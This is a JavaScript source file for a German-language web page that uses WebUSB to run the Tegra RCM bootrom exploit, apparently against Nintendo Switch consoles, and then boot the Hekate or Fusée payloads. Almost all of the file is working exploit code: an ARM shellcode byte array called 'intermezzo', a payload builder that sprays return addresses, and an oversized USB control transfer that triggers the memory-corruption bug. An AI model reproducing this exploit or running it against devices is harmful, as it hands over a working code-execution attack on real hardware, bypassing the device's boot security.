const intermezzo = new Uint8Array([
0x44, 0x00, 0x9F, 0xE5, 0x01, 0x11, 0xA0, 0xE3, 0x40, 0x20, 0x9F, 0xE5, 0x00, 0x20, 0x42, 0xE0,
0x08, 0x00, 0x00, 0xEB, 0x01, 0x01, 0xA0, 0xE3, 0x10, 0xFF, 0x2F, 0xE1, 0x00, 0x00, 0xA0, 0xE1,
0x2C, 0x00, 0x9F, 0xE5, 0x2C, 0x10, 0x9F, 0xE5, 0x02, 0x28, 0xA0, 0xE3, 0x01, 0x00, 0x00, 0xEB,
0x20, 0x00, 0x9F, 0xE5, 0x10, 0xFF, 0x2F, 0xE1, 0x04, 0x30, 0x90, 0xE4, 0x04, 0x30, 0x81, 0xE4,
0x04, 0x20, 0x52, 0xE2, 0xFB, 0xFF, 0xFF, 0x1A, 0x1E, 0xFF, 0x2F, 0xE1, 0x20, 0xF0, 0x01, 0x40,
0x5C, 0xF0, 0x01, 0x40, 0x00, 0x00, 0x02, 0x40, 0x00, 0x00, 0x01, 0x40
]);

const RCM_PAYLOAD_ADDRESS = 0x40010000;
const INTERMEZZO_LOCATION = 0x4001F000;
const PAYLOAD_LOAD_BLOCK = 0x40020000;

const PAYLOAD_CONFIG = {
hekate: { versionSelectId: "hekateVersion", releaseLinkId: "hekate-release-link" },
fusee: { versionSelectId: "fuseeVersion", releaseLinkId: "atmosphere-release-link" },
};

let payloadManifest = null;
let device;

function createRCMPayload(intermezzo, payload) {
const rcmLength = 0x30298;

const intermezzoAddressRepeatCount = (INTERMEZZO_LOCATION - RCM_PAYLOAD_ADDRESS) / 4;

const rcmPayloadSize = Math.ceil((0x2A8 + (0x4 * intermezzoAddressRepeatCount) + 0x1000 + payload.byteLength) / 0x1000) * 0x1000;

const rcmPayload = new Uint8Array(new ArrayBuffer(rcmPayloadSize))
const rcmPayloadView = new DataView(rcmPayload.buffer);

rcmPayloadView.setUint32(0x0, rcmLength, true);

for (let i = 0; i < intermezzoAddressRepeatCount; i++) {
rcmPayloadView.setUint32(0x2A8 + i * 4, INTERMEZZO_LOCATION, true);
}

rcmPayload.set(intermezzo, 0x2A8 + (0x4 * intermezzoAddressRepeatCount));
rcmPayload.set(payload, 0x2A8 + (0x4 * intermezzoAddressRepeatCount) + 0x1000);

return rcmPayload;
}

function bufferToHex(data) {
let result = "";
for (let i = 0; i < data.byteLength; i++)
result += data.getUint8(i).toString(16).padStart(2, "0");
return result;
}

async function write(device, data) {
let length = data.length;
let writeCount = 0;
const packetSize = 0x1000;

while (length) {
const dataToTransmit = Math.min(length, packetSize);
length -= dataToTransmit;

const chunk = data.slice(0, dataToTransmit);
data = data.slice(dataToTransmit);
await device.transferOut(1, chunk);
writeCount++;
}

return writeCount;
}

function readFileAsArrayBuffer(file) {
return new Promise((res, rej) => {
const reader = new FileReader();
reader.onload = e => {
res(e.target.result);
}
reader.readAsArrayBuffer(file);
});
}

function logOutput(...message) {
document.getElementById("output").value += message.join(" ") + "\n";
}

function populateVersionSelect(payloadType, entry) {
const select = document.getElementById(PAYLOAD_CONFIG[payloadType].versionSelectId);
select.innerHTML = "";

for (const versionEntry of entry.versions) {
const option = document.createElement("option");
option.value = versionEntry.version;
option.textContent = versionEntry.version === entry.latest
? `v${versionEntry.version} (neueste)`
: `v${versionEntry.version}`;
select.appendChild(option);
}

select.value = entry.latest;
updateReleaseLink(payloadType, entry.latest);
}

function updateReleaseLink(payloadType, version) {
const entry = payloadManifest[payloadType];
const versionEntry = entry.versions.find((v) => v.version === version);
if (!versionEntry) return;

const link = document.getElementById(PAYLOAD_CONFIG[payloadType].releaseLinkId);
link.href = versionEntry.url;
}

function getSelectedPayloadType() {
return document.forms.mainForm.payload.value;
}

function syncVersionSelectState() {
const selectedType = getSelectedPayloadType();
for (const payloadType of Object.keys(PAYLOAD_CONFIG)) {
document.getElementById(PAYLOAD_CONFIG[payloadType].versionSelectId).disabled = selectedType !== payloadType;
}
}

function getPayloadPath(payloadType) {
const entry = payloadManifest[payloadType];
const version = document.getElementById(PAYLOAD_CONFIG[payloadType].versionSelectId).value;
const versionEntry = entry.versions.find((v) => v.version === version);
if (!versionEntry) {
throw new Error(`Version ${version} not found for ${payloadType}`);
}
return `payloads/${payloadType}/${versionEntry.file}`;
}

async function fetchPayloadArrayBuffer(url) {
const response = await fetch(url);
if (!response.ok) {
throw new Error(`Failed to load payload (${response.status})`);
}
return response.arrayBuffer();
}

async function launchPayload(payload) {
await device.open();
logOutput(`Verbunden mit ${device.manufacturerName} ${device.productName}`);

await device.claimInterface(0);

const deviceID = await device.transferIn(1, 16);
logOutput(`Geräte-ID: ${bufferToHex(deviceID.data)}`);


const rcmPayload = createRCMPayload(intermezzo, payload);
logOutput("Sende Payload...");
const writeCount = await write(device, rcmPayload);
logOutput("Payload gesendet!");

if (writeCount % 2 !== 1) {
logOutput("Wechsle zu höherem Buffer...");
await device.transferOut(1, new ArrayBuffer(0x1000));
}

logOutput("Löse Schwachstelle aus...");
const vulnerabilityLength = 0x7000;
const smash = await device.controlTransferIn({
requestType: 'standard',
recipient: 'interface',
request: 0x00,
value: 0x00,
index: 0x00
}, vulnerabilityLength);
}

async function loadPayloadManifest() {
const response = await fetch("payloads/manifest.json");
if (!response.ok) {
throw new Error("Failed to load payload manifest");
}
payloadManifest = await response.json();
populateVersionSelect("hekate", payloadManifest.hekate);
populateVersionSelect("fusee", payloadManifest.fusee);
syncVersionSelectState();
}

document.getElementById("goButton").addEventListener("click", async () => {
if (!navigator.usb) {
logOutput("Browser unterstützt WebUSB nicht! Siehe Anleitung unten.");
return;
}
logOutput("Fordere Zugriff auf USB-Gerät an...");
try {
device = await navigator.usb.requestDevice({ filters: [{ vendorId: 0x0955 }] });
} catch (e) {
logOutput(e);
return;
}

const payloadType = getSelectedPayloadType();
logOutput(`Bereite Start von ${payloadType} vor...`);

let payload;
if (payloadType === "uploaded") {
const file = document.getElementById("payloadUpload").files[0];
if (!file) {
alert("Keine Datei ausgewählt.");
return;
}
payload = new Uint8Array(await readFileAsArrayBuffer(file));
} else {
if (!payloadManifest) {
logOutput("Payload-Manifest konnte nicht geladen werden.");
return;
}
try {
const payloadURL = getPayloadPath(payloadType);
const version = document.getElementById(PAYLOAD_CONFIG[payloadType].versionSelectId).value;
logOutput(`Lade ${payloadManifest[payloadType].name} v${version}...`);
const buffer = await fetchPayloadArrayBuffer(payloadURL);
payload = new Uint8Array(buffer);
} catch (e) {
logOutput(e.message || e);
return;
}
}

try {
await launchPayload(payload);
} catch (e) {
logOutput(e.message || e);
}
});

document.getElementById("payloadUpload").addEventListener("change", () => {
document.forms.mainForm.payload.value = "uploaded";
syncVersionSelectState();
});

for (const payloadType of Object.keys(PAYLOAD_CONFIG)) {
document.getElementById(PAYLOAD_CONFIG[payloadType].versionSelectId).addEventListener("change", (event) => {
updateReleaseLink(payloadType, event.target.value);
});
}

for (const input of document.querySelectorAll('input[name="payload"]')) {
input.addEventListener("change", syncVersionSelectState);
}

loadPayloadManifest().catch((error) => {
logOutput(`Payload-Manifest konnte nicht geladen werden: ${error.message || error}`);
});
